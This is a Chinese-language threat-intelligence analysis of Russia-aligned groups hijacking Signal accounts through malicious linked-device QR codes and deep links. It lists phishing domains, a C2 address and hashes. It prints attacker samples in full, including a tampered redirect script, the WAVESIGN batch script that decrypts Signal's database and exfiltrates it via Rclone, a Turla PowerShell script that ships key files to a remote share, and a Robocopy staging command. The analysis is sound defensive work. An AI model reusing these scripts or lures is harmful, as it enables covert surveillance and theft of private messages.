# [APT] Signal与WhatsApp已关联设备（Linked Devices）二维码与URI劫持

* **攻击类型**：跨端即时通讯账号劫持 / 滥用「已关联设备（Linked Devices）」二维码与深度链接 URI 诱导绑定（同步配合浏览器地理定位权限窃取）
* **活跃时间与地区**：2022 年（UNC4221 早期安全告警钓鱼）至 2025 年 2 月（Google GTIG 披露） · 主要波及乌克兰军政人员、记者、社会活动人士，并扩散至全球高价值加密通讯目标（另含前线战场物理缴获设备的近场绑定行动） · 原文未公布具体统一感染人数，但披露涉及 UNC5792、UNC4221、APT44（Sandworm）、Turla 及白俄罗斯关联组织 UNC1151 等至少 5 个国家级/国家关联威胁集群，目标横跨 Signal、WhatsApp 与 Telegram
* **涉事软件与样本**：
  * **涉事平台与仿冒载体**：Signal Messenger（Android / iOS / Signal Desktop）、WhatsApp、Telegram；乌克兰炮兵指挥软件 Kropyva（仿冒其组网组件 `Тенета` / Teneta）
  * **关联威胁组织**：UNC5792（部分重叠 CERT-UA `UAC-0195`）、UNC4221（CERT-UA `UAC-0185`）、APT44（又名 Sandworm / Seashell Blizzard，归因俄总参谋部情报总局 GRU 下属 GTsST）、Turla（归因俄 FSB 第 16 中心）、UNC1151（白俄罗斯关联威胁集群）
  * **钓鱼域名与 C2 基础设施**：
    * UNC5792 仿冒加群域名：`add-signal-group[.]com`、`add-signal-groups[.]com`、`group-signal[.]com`、`groups-signal[.]site`、`signal-device-off[.]online`、`signal-group-add[.]com`、`signal-group[.]site`、`signal-group[.]tech`、`signal-groups-add[.]com`、`signal-groups[.]site`、`signal-groups[.]tech`、`signal-security[.]online`、`signal-security[.]site`、`signalgroup[.]site`、`signals-group[.]com`
    * UNC4221 仿冒域名：`signal-confirm[.]site`、`confirm-signal[.]site`（设备配对引导钓鱼页）、`signal-protect[.]host`（仿冒 Signal 安全告警页）、`teneta.join-group[.]online`、`teneta.add-group[.]site`、`group-teneta[.]online`、`helperanalytics[.]ru`、`teneta[.]group`、`group.kropyva[.]site`（仿冒 Kropyva 组网群组邀请页）
    * APT44 动态设备绑定二维码服务端：`150.107.31[.]194:18000`
  * **恶意 URI、载荷与本地窃密工具**：设备绑定协议 `sgnl://linkdevice?uuid=...&pub_key=...`；浏览器地理定位窃取 JS 载荷 `PINPOINT`；Android 恶意软件 `Infamous Chisel`；Windows 批处理窃密脚本 `WAVESIGN`（调用 `sqlcipher.exe`、`sqldiff.exe` 与 `rc.exe` / Rclone）；Turla PowerShell 打包脚本；UNC1151 `Robocopy` 目录暂存命令
  * **高危权限与敏感目标数据**：即时通讯多端关联设备同步权限（实时明文收发同步）、浏览器 `GeoLocation` 地理定位权限、本地 Signal 数据库 `db.sqlite` 及解密密钥配置 `config.json`
  * **样本 MD5 哈希**：`e078778b62796bab2d7ab2b04d6b01bf`（UNC5792 篡改版群组邀请 HTML 代码）；`a97a28276e4f88134561d938f60db495`、`b379d8f583112cad3cf60f95ab3a67fd`、`b27ff24870d93d651ee1d8e06276fa98`（APT44 `WAVESIGN` 批处理脚本）

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：目标侦察与多伪装诱饵投递（远端鱼叉与战地近场并进）

* **行为序列与强迫交互**：
  1. **远端鱼叉诱骗（UNC5792 / UNC4221）**：针对军方人员、政府官员、记者及活动人士，攻击者将恶意设备绑定链接或二维码伪装成受信任联系人发来的 Signal 群组邀请（如 `signal-groups[.]tech`）、Signal 官方设备配对指南（`signal-confirm[.]site`）、Signal 官方安全告警（2022 年早期 `signal-protect[.]host` 行动），或精准定制为乌克兰军队使用的炮兵制导系统 Kropyva 组网组件页面（`teneta.add-group[.]site`）。
  2. **战地近场物理绑定（APT44）**：除远端钓鱼外，APT44 向前线部署的俄军部队提供动态二维码生成服务（`150.107.31[.]194:18000`），当在战场上缴获尚未锁定或已解锁的乌军人员移动终端时，直接近场生成恶意配对二维码完成绑定。
* **真实诱骗原话 / 界面文案**：

> **【原文转述话术（远端钓鱼伪装场景）】**
> * 攻击者将原本用于绑定新设备的恶意二维码与深度链接，伪装成来自受信任联系人的 Signal 群组邀请、Signal 官方网站提供的合法设备配对指引、Signal 安全警报或乌军专用 Kropyva 炮兵组网应用入口，诱使目标在无防备状态下启动设备关联流程。

#### 阶段 2：克隆落地页加载、URI 偷梁换柱与浏览器地理定位摸底

* **行为序列与强迫交互**：
  1. **UNC5792 篡改加群重定向逻辑**：目标打开 `signal-groups[.]tech` 等克隆页面，页面外观与官方 Signal 群组邀请页别无二致；但攻击者删除了原本读取 URL Hash 并拼接 `sgnl://signal.group/` 的逻辑，将其硬编码替换为指向攻击者受控 Signal 实例的 `sgnl://linkdevice?uuid=...&pub_key=...`，并在 `window.onload` 或用户点击按钮时触发。
  2. **UNC4221 三类钓鱼套件变体**：
     * 变体 A：钓鱼页先将目标重定向至 `signal-confirm[.]site` 等二级基础设施，冒充 Signal 官方设备配对说明引导扫码；
     * 变体 B：直接在 Kropyva 组网主题主站（`teneta.add-group[.]site`）内嵌授权按钮与恶意绑定二维码；
     * 变体 C（2022 年早期）：以伪造的 Signal 安全告警页面（`signal-protect[.]host`）制造紧迫感诱导操作。
  3. **同步地理定位收集（`PINPOINT`）**：在 UNC4221 的 Kropyva 仿冒页面加载期间，轻量级 JS 载荷 `PINPOINT` 主动调用浏览器 `GeoLocation API`，向受害者端侧弹出位置权限请求，试图同步回传受害者精确地理坐标与基础主机信息。
* **真实诱骗原话 / 界面文案**：

> **【UNC4221 仿冒 Kropyva 组网页面（`teneta.add-group[.]site`）界面文案】**
> * `"Тенета Групи"`（《天网》群组 / Teneta 群组）
> * `"Додати групу"`（添加群组）
> * `"Тип з'єднання"`（连接类型） / `"Транспорт: Signal"`（传输方式：Signal） / `"Інтеграція сигналу"`（Signal 集成）
> * `"Авторизуватись у Signal"`（登录 Signal）
>
> **【浏览器地理定位权限弹窗（`PINPOINT` JS 触发）】**
> * `"Allow https://teneta.add-group.site:443 to use your location?"`（允许 `https://teneta.add-group.site:443` 使用您的位置信息吗？）
>
> **【UNC5792 克隆邀请页回退按钮文案】**
> * `"No group found."`（未找到群组——仅保留在合法模板对比代码中）

#### 阶段 3：端侧强迫交互与「Linked Devices」扫码/确认绑定

* **行为序列与强迫交互**：
  1. **URI 自动拉起绑定确认（UNC5792）**：当受害者在手机浏览器打开克隆群组邀请页或点击加入按钮时，恶意 `sgnl://linkdevice?...` URI 直接唤起本机 Signal 客户端的“关联新设备”授权弹窗；部分受害者因惯性误以为是加群确认而点击通过。
  2. **二维码诱导扫码绑定（UNC4221）**：在仿冒 Kropyva 的 `teneta.add-group[.]site` 页面中，受害者点击绿色 `"Авторизуватись у Signal"`（登录 Signal）按钮后，页面弹出白色模态框展示恶意二维码并提示扫码授权；受害者使用手机 Signal 扫一扫功能扫描该二维码，实质上将自己的 Signal 账号与 UNC4221 控制的远程实例完成了多端关联。
  3. **近场物理扫码（APT44）**：前线人员直接操作已解锁的缴获手机，打开 Signal「已关联设备」扫描 `150.107.31[.]194:18000` 实时生成的二维码完成配对。
* **真实诱骗原话 / 界面文案**：

> **【UNC4221 恶意二维码弹窗文案】**
> * `"Відскануйте QR у Signal"`（在 Signal 中扫描 QR 码）

![阶段 3 实景（报告原图）：UNC4221 仿冒乌军 Kropyva 组网页面（teneta.add-group.site）先请求浏览器定位权限，点击「Авторизуватись у Signal」后弹出「Відскануйте QR у Signal」诱导扫码绑定攻击者受控实例](../../assets/report_screenshots/p2_cred/cloud-google-com-488a65e550_e31f0987.png)

#### 阶段 4：零木马实时同步窃听与多端本地加密库收割

* **行为序列与强迫交互**：
  1. **加密会话实时明文镜像**：关联设备绑定一旦生效，受害者后续收发的所有 Signal 端到端加密消息都会被协议原生同步投递到攻击者控制的 Signal 实例中。攻击者无需攻破手机系统、无需植入木马，也无需破解加密算法即可长期隐蔽窃听；由于缺乏集中式账户审计告警，此类入侵在实网中往往长期不被受害者察觉。
  2. **失陷终端本地数据库兜底窃密**：除滥用“已关联设备”外，多家俄白背景威胁集群还在已控终端直接窃取 Signal 本地存储：
     * **APT44**：在 Android 端利用 `Infamous Chisel` 递归检索 Signal 等即时通讯软件本地数据库文件；在 Windows 端运行 `WAVESIGN` 批处理脚本，周期性解密本地 `db.sqlite`、比对增量消息并通过 Rclone（`rc.exe`）外传；
     * **Turla**：在后渗透阶段使用 PowerShell 脚本打包窃取 `C:\Users\..\AppData\Roaming\SIGNAL\config.json` 与 `sql\db.sqlite` 并复制至远程共享目录；
     * **UNC1151**：直接调用 `Robocopy` 将 `%userprofile%\AppData\Roaming\Signal` 全目录暂存至 `C:\Users\Public\data\signa` 伺机外传。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

---

### 真实样本静态逆向与代码对抗特征

1. **UNC5792 合法加群模板与恶意 `linkdevice` URI 篡改对比**
   * 合法 Signal 群组邀请跳转脚本（Figure 2）：
```javascript
function doRedirect() {
if (window.location.hash) {
var redirect = "sgnl://signal.group/" + window.location.hash
document.getElementById('go-to-group').href = redirect
window.location = redirect
} else {
document.getElementById('join-button').innerHTML = "No group found."
window.onload = doRedirect
```
   * UNC5792 恶意修改后的设备绑定跳转脚本（Figure 3，MD5 `e078778b62796bab2d7ab2b04d6b01bf`）：将协议路径由 `sgnl://signal.group/` 替换为硬编码了攻击者 `uuid` 与 `pub_key` 的 `sgnl://linkdevice`，并直接赋值到按钮 `href` 与 `window.location`：
```javascript
function doRedirect() {
var redirect = 'sgnl://linkdevice
uuid=h_8WKmzwam_jtUeoD_NQyg%3D%3D
pub_key=Ba0212mHrGIy4t%2FzCCkKkRKwiS0osyeLF4j1v8DKn%2Fg%2B'
//redirect=encodeURIComponent(redirect)
document.getElementById('go-to-group').href = redirect
window.location = redirect
window.onload = doRedirect
```

2. **APT44 `WAVESIGN` Windows 批处理增量窃密脚本（Figure 7）**
   * 调用本地 `sqlcipher.exe` 配合 `config.json` 中的密钥 `PRAGMA key="x'%key%'"` 将加密 SQLite 数据库导出为明文临时库，再利用 `sqldiff.exe` 计算新旧库差异，最后经 `rc.exe`（Rclone）外传至 `si:SignalFresh/sqlorig`：
```bat
if %proflag%==1 (
    C:\ProgramData\Signal\Storage\sqlcipher.exe %new% "PRAGMA key=""x'%key%'"";" ".recover" > NUL
    copy /y %new% C:\ProgramData\Signal\Storage\Signal\sqlorig\db.sqlite
    C:\ProgramData\Signal\Storage\rc.exe copy -P -I --log-file=C:\ProgramData\Signal\Storage\rclog.txt --log-level INFO C:\ProgramData\Signal\Storage\Signal\sqlorig si:SignalFresh/sqlorig
    del C:\ProgramData\Signal\Storage\Signal\log*
    rmdir /s /q C:\ProgramData\Signal\Storage\sql
    move C:\ProgramData\Signal\Storage\Signal\sql C:\ProgramData\Signal\Storage\sql
) ELSE (
    C:\ProgramData\Signal\Storage\sqlcipher.exe %old% "PRAGMA key=""x'%key%'"";" ".recover" > NUL
    C:\ProgramData\Signal\Storage\sqlcipher.exe %old% "PRAGMA key=""x'%key%'"";select count(*) from sqlite_master;ATTACH DATABASE '%old_dec%' AS plaintext KEY '';SELECT sqlcipher_export('plaintext');DETACH DATABASE plaintext;"
    C:\ProgramData\Signal\Storage\sqlcipher.exe %new% "PRAGMA key=""x'%key%'"";" ".recover" > NUL
    C:\ProgramData\Signal\Storage\sqlcipher.exe %new% "PRAGMA key=""x'%key%'"";select count(*) from sqlite_master;ATTACH DATABASE '%new_dec%' AS plaintext KEY '';SELECT sqlcipher_export('plaintext');DETACH DATABASE plaintext;"
    C:\ProgramData\Signal\Storage\sqldiff.exe --primarykey --vtab %old_dec% %new_dec% > %diff_name%
    del /s %old_dec% %new_dec%

    rmdir /s /q C:\ProgramData\Signal\Storage\sql
    move C:\ProgramData\Signal\Storage\Signal\sql C:\ProgramData\Signal\Storage\sql

    powershell -Command "move C:\ProgramData\Signal\Storage\log.tmp C:\ProgramData\Signal\Storage\Signal\log$(Get-Date -f """ddMMyyyyHHmmss""").tmp"
)
```

3. **Turla PowerShell 打包外传脚本（Figure 8）与 UNC1151 Robocopy 暂存命令（Figure 9）**
```powershell
$TempPath = $env:tmp
$TempPath = $env:temp

$ComputerName = $env:computername
$DFSRoot = "\\redacted"
$RRoot = $DFSRoot + "resource\"

$frand = Get-Random -Minimum 1 -Maximum 10000

Get-ChildItem "C:\Users\..\AppData\Roaming\SIGNAL\config.json" | Out-File $treslocal -Append
Get-ChildItem "C:\Users\..\AppData\Roaming\SIGNAL\sql\db.sqlite" | Out-File $treslocal -Append

$file1 = $ComputerName + "_" + $frand + "sig.zip"
$zipfile = $TempPath + "\" + $file1
$resfile = $RRoot + $file1
Compress-Archive -Path "C:\Users\..\AppData\Roaming\SIGNAL\config.json" -DestinationPath $zipfile
Copy-Item -Path $zipfile -Destination $resfile -Force
Remove-Item -Path $zipfile -Force
```
```bat
C:\Windows\system32\cmd.exe /C cd %appdata% && robocopy "%userprofile%\AppData\Roaming\Signal" C:\Users\Public\data\signa /S
```

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [Signals of Trouble: Multiple Russia-Aligned Threat Actors Actively Targeting Signal Messenger - Google GTIG](https://cloud.google.com/blog/topics/threat-intelligence/russia-targeting-signal-messenger)
